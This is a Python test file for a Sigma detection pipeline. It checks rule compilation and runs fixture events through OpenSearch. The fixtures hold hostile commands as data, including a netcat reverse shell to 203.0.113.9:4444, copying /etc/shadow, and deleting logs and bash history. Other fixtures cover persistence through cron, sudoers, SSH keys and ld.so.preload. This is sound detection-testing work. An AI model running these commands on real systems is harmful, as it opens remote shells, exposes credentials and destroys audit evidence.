"""Item 49: Sigma rules compile through the VYREX pipeline and match real telemetry shapes.

Unit tests need no services. The fixture tests index agent-shaped events into a throwaway
OpenSearch index (the mapping the workers create) and run every rule the way sigma_eval does.
They run when OPENSEARCH_URL is set (scripts/test-live.sh intel); the index is deleted
afterwards.
"""
import importlib.util
import os
import re
import sys
import time
import uuid
from pathlib import Path

import httpx
import pytest
import yaml

HERE = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(HERE))
import sigma_eval as se  # noqa: E402
import sigma_pipeline as sp  # noqa: E402

RULES = HERE / "rules"
SIGMAHQ_UNSUPPORTED = {  # rule file -> the field it needs that the agent does not collect
    "file_event_lnx_persistence_sudoers_files.yml": "Image",
    "file_event_lnx_wget_download_file_in_tmp_dir.yml": "Image",
    "net_connection_lnx_back_connect_shell_dev.yml": "Image",
    "net_connection_lnx_crypto_mining_indicators.yml": "DestinationHostname",
    "net_connection_lnx_domain_localtonet_tunnel.yml": "DestinationHostname",
    "net_connection_lnx_ngrok_tunnel.yml": "DestinationHostname",
    "proc_creation_lnx_omigod_scx_runasprovider_executescript.yml": "LogonId",
    "proc_creation_lnx_omigod_scx_runasprovider_executeshellcommand.yml": "LogonId",
}


def all_rules():
    return sorted(RULES.rglob("*.yml"))


def test_every_rule_compiles_with_pysigma_or_is_a_known_unsupported_one():
    modes = {f.name: se.compile_rule(f.read_text())[1] for f in all_rules()}
    unsupported = {n: m for n, m in modes.items() if m.startswith("unsupported")}
    assert set(unsupported) == set(SIGMAHQ_UNSUPPORTED)
    for name, field in SIGMAHQ_UNSUPPORTED.items():
        assert unsupported[name] == f"unsupported: needs {field}"
    assert not [n for n, m in modes.items() if m == "fallback"], "pySigma must compile every rule"
    assert sum(m == "pysigma" for m in modes.values()) >= 137


def test_compiled_queries_use_only_fields_the_agent_produces():
    produced = {"kind"} | {f"payload.{f}" for f in (
        "exe", "cmdline", "parent_exe", "parent_cmdline", "cwd", "user", "pid", "ppid",
        "path", "change", "mode", "remote_ip", "remote_port", "local_ip", "local_port",
        "direction")}
    field = re.compile(r"(?<![\\\w.*])([a-z_]+(?:\.[a-z_]+)*):(?!\\)")
    for f in all_rules():
        queries, _mode = se.compile_rule(f.read_text())
        for q in queries or []:
            used = set(field.findall(re.sub(r"'[^']*'", "", q)))
            assert used <= produced, f"{f.name}: {used - produced}"


def test_initiated_true_means_an_outbound_flow():
    rule = """
title: t
id: 0d9a3c2e-0000-4000-8000-000000000001
logsource: {product: linux, category: network_connection}
detection:
  sel: {Initiated: 'true', DestinationPort: 4444}
  condition: sel
"""
    q, mode = se.compile_rule(rule)
    assert mode == "pysigma"
    assert "payload.direction:outbound" in q[0] and "kind:network_flow" in q[0]


def test_an_auditd_rule_is_reported_not_silently_compiled():
    rule = """
title: t
id: 0d9a3c2e-0000-4000-8000-000000000002
logsource: {product: linux, service: auditd}
detection:
  sel: {type: EXECVE, a0: cat}
  condition: sel
"""
    q, mode = se.compile_rule(rule)
    assert q is None and mode.startswith("unsupported")


def agg(host, subjects):
    return {"by_host": {"buckets": [{"key": host, "doc_count": sum(n for _, n in subjects),
            "by_subj": {"buckets": [{"key": s, "doc_count": n,
                                     "first": {"value_as_string": "2026-12-18T01:00:00.000Z"},
                                     "last": {"value_as_string": "2026-12-18T01:05:00.000Z"},
                                     "sample": {"hits": {"hits": [{"_source": {"event_id": "e1"}}]}}}
                                    for s, n in subjects]}}]}}


def test_one_finding_per_host_rule_and_subject_with_event_times():
    rule = {"file": "sigmahq/linux/process_creation/x.yml", "mode": "pysigma", "source": "sigmahq",
            "domain": "endpoint", "subject": "payload.cmdline",
            "meta": {"id": "abcdef12-0000", "title": "T", "level": "high",
                     "tags": ["attack.execution", "attack.t1059.004"]}}
    fs = se.findings_from(rule, "q", agg("h1", [("bash -i", 2), ("sh -c id", 1)]))
    assert len(fs) == 2 and len({f["fingerprint"] for f in fs}) == 2
    f = fs[0]
    assert (f["rule_id"], f["severity"], f["attack"], f["domain"]) == ("sigma.abcdef12", "HIGH", "T1059.004", "endpoint")
    assert f["evidence"]["first_event_at"] == "2026-12-18T01:00:00.000Z"
    assert f["evidence"]["subject"] == "bash -i" and f["evidence"]["rule_source"] == "sigmahq"


def test_network_findings_keep_their_pre_item_49_fingerprint():
    import db
    rule = {"file": "vyrex/susp_egress.yml", "mode": "pysigma", "source": "vyrex",
            "domain": "network", "subject": "payload.remote_ip",
            "meta": yaml.safe_load((RULES / "vyrex" / "susp_egress.yml").read_text())}
    a = agg("h1", [("203.0.113.9", 1)])
    a["by_host"]["buckets"][0]["by_subj"]["buckets"][0]["by_port"] = {"buckets": [{"key": 4444}]}
    (f,) = se.findings_from(rule, "q", a)
    assert f["fingerprint"] == db.fp("sigma", "h1", "network", "sigma.6b1c2d3e", "203.0.113.9", 4444)
    assert f["port"] == 4444 and f["evidence"]["remote_ip"] == "203.0.113.9"


# ------------------------------------------------------------------ fixtures in OpenSearch --
OS_URL = os.getenv("OPENSEARCH_URL")
needs_os = pytest.mark.skipif(not OS_URL, reason="OPENSEARCH_URL not set (scripts/test-live.sh intel)")


def proc(cmd, exe, parent="sshd", parent_exe="/usr/sbin/sshd"):
    return {"kind": "process_event", "payload": {"action": "exec", "pid": 4242, "ppid": 10,
            "name": exe.rsplit("/", 1)[-1], "cmdline": cmd, "exe": exe, "cwd": "/root",
            "user": "root", "uid": 0, "parent_name": parent, "parent_exe": parent_exe}}


def fim(path, change="created", mode="0644"):
    return {"kind": "fim_event", "payload": {"path": path, "change": change, "mode": mode}}


def flow(ip, port):
    return {"kind": "network_flow", "payload": {"proto": "tcp", "direction": "outbound",
            "local_ip": "10.0.0.5", "local_port": 40000, "remote_ip": ip, "remote_port": port}}


# (event, rule files that must fire on it). Commands follow Atomic Red Team / common usage,
# not the rule text.
POSITIVE = [
    (proc("cp /etc/shadow /tmp/s.bak", "/usr/bin/cp"), {"proc_creation_lnx_cp_passwd_or_shadow_tmp.yml"}),
    (proc("chattr -i /etc/resolv.conf", "/usr/bin/chattr"), {"proc_creation_lnx_chattr_immutable_removal.yml"}),
    (proc("rm -rf /var/log/messages", "/usr/bin/rm"), {"proc_creation_lnx_clear_logs.yml"}),
    (proc("rm /root/.bash_history", "/usr/bin/rm"), {"proc_creation_lnx_susp_history_delete.yml"}),
    (proc("nc 203.0.113.9 4444 -e /bin/bash", "/usr/bin/nc"), {"proc_creation_lnx_netcat_reverse_shell.yml"}),
    (proc("/tmp/payload", "/tmp/payload"), {"proc_creation_lnx_susp_execution_tmp_folder.yml"}),
    (fim("/etc/cron.d/persist"), {"file_event_lnx_susp_cron_file_created.yml"}),
    (fim("/root/.ssh/authorized_keys", "modified", "0600"), {"fim_ssh_authorized_keys.yml"}),
    (fim("/usr/local/bin/helper", "attr", "4755"), {"fim_setuid_setgid.yml"}),
    (fim("/etc/systemd/system/art.service"), {"fim_systemd_unit.yml"}),
    (fim("/etc/ld.so.preload", "modified"), {"fim_ld_preload.yml"}),
    (fim("/etc/sudoers", "modified", "0440"), {"fim_sudoers.yml"}),
    (fim("/etc/sudoers.d/90-art"), {"fim_sudoers.yml"}),
    (fim("/tmp/evilBinary", "attr", "4755"), {"fim_setuid_setgid.yml"}),   # FIM_SETID_PATHS (item 51)
    (flow("203.0.113.9", 4444), {"susp_egress.yml", "net_connection_lnx_susp_malware_callback_port.yml"}),
]
# Routine administration that no rule at level medium or above may flag.
BENIGN = [
    proc("ls -la /srv", "/usr/bin/ls"), proc("apt-get update", "/usr/bin/apt-get"),
    proc("systemctl status nginx", "/usr/bin/systemctl"), proc("tar czf /backup/srv.tgz /srv", "/usr/bin/tar"),
    proc("python3 /opt/app/manage.py migrate", "/usr/bin/python3"),
    proc("curl -fsS https://repo.internal/health", "/usr/bin/curl"),
    fim("/etc/hostname", "modified"), fim("/etc/sudo_logsrvd.conf", "modified"), fim("/usr/bin/vim.basic", "modified", "0755"),
    flow("10.0.0.20", 5432),
]


def workers_storage():
    spec = importlib.util.spec_from_file_location("wstorage", HERE.parent / "workers" / "storage.py")
    ws = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(ws)
    return ws


@pytest.fixture(scope="module")
def index():
    ws = workers_storage()
    name = f"vyrex-sigma-test-{uuid.uuid4().hex[:8]}"
    r = httpx.put(f"{OS_URL}/{name}", json=ws._OS_INDEX_BODY, timeout=30)
    assert r.status_code < 300, r.text
    now = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())
    lines = []
    for i, ev in enumerate([e for e, _ in POSITIVE] + BENIGN):
        doc = {"event_id": str(uuid.uuid4()), "agent_id": "a", "host": {"host_id": f"h{i}", "hostname": f"h{i}"},
               "collected_at": now, "ingested_at": now, **ev}
        lines += ['{"index": {}}', __import__("json").dumps(doc)]
    r = httpx.post(f"{OS_URL}/{name}/_bulk?refresh=true", content="\n".join(lines) + "\n",
                   headers={"Content-Type": "application/x-ndjson"}, timeout=30)
    assert r.status_code < 300 and not r.json()["errors"], r.text[:400]
    yield name
    httpx.delete(f"{OS_URL}/{name}", timeout=30)


def hits_by_host(index_name):
    """{host: {rule file name: level}} for every rule, run as sigma_eval runs it."""
    rules, _stats = se.load_rules(RULES)
    out = {}
    for rule in rules:
        network = rule["subject"] == "payload.remote_ip"
        field = se.agg_field(OS_URL, index_name, rule["subject"])
        for q in rule["queries"]:
            r = httpx.post(f"{OS_URL}/{index_name}/_search", json=se.search_body(q, field, network, None), timeout=30)
            assert r.status_code < 300, f"{rule['file']}: {r.text[:300]}"
            for f in se.findings_from(rule, q, r.json().get("aggregations", {})):
                out.setdefault(f["asset_id"], {})[Path(rule["file"]).name] = f["severity"]
    return out


@needs_os
def test_fixtures_fire_the_expected_rules_and_routine_admin_stays_quiet(index):
    got = hits_by_host(index)
    for i, (_ev, want) in enumerate(POSITIVE):
        missing = want - set(got.get(f"h{i}", {}))
        assert not missing, f"positive {i} ({_ev['payload']}) missed by {missing}"
    for j, ev in enumerate(BENIGN, start=len(POSITIVE)):
        loud = {r: s for r, s in got.get(f"h{j}", {}).items() if s not in ("LOW", "INFO")}
        assert not loud, f"benign {ev['payload']} flagged by {loud}"


@needs_os
def test_an_index_created_before_item_49_is_queried_through_keyword_subfields():
    # The workers' index body before item 49: payload left to dynamic mapping (telemetry-v1).
    import copy
    body = copy.deepcopy(workers_storage()._OS_INDEX_BODY)
    body["mappings"]["properties"]["payload"] = {"type": "object", "enabled": True}
    name = f"vyrex-sigma-legacy-{uuid.uuid4().hex[:8]}"
    assert httpx.put(f"{OS_URL}/{name}", json=body, timeout=30).status_code < 300
    ev, want = POSITIVE[0]
    doc = {"event_id": "x", "host": {"host_id": "legacy", "hostname": "legacy"},
           "collected_at": "2026-12-18T00:00:00Z", **ev}
    try:
        assert httpx.post(f"{OS_URL}/{name}/_doc?refresh=true", json=doc, timeout=30).status_code < 300
        se._TYPES.pop((OS_URL, name), None)
        assert se.agg_field(OS_URL, name, "payload.cmdline") == "payload.cmdline.keyword"
        rules, _ = se.load_rules(RULES)
        (rule,) = [r for r in rules if Path(r["file"]).name in want]
        q = se.adapt_query(OS_URL, name, rule["queries"][0])
        assert "payload.cmdline.keyword:" in q and "payload.exe.keyword:" in q
        r = httpx.post(f"{OS_URL}/{name}/_search", json=se.search_body(
            q, "payload.cmdline.keyword", False, None), timeout=30)
        assert len(se.findings_from(rule, q, r.json()["aggregations"])) == 1
    finally:
        httpx.delete(f"{OS_URL}/{name}", timeout=30)
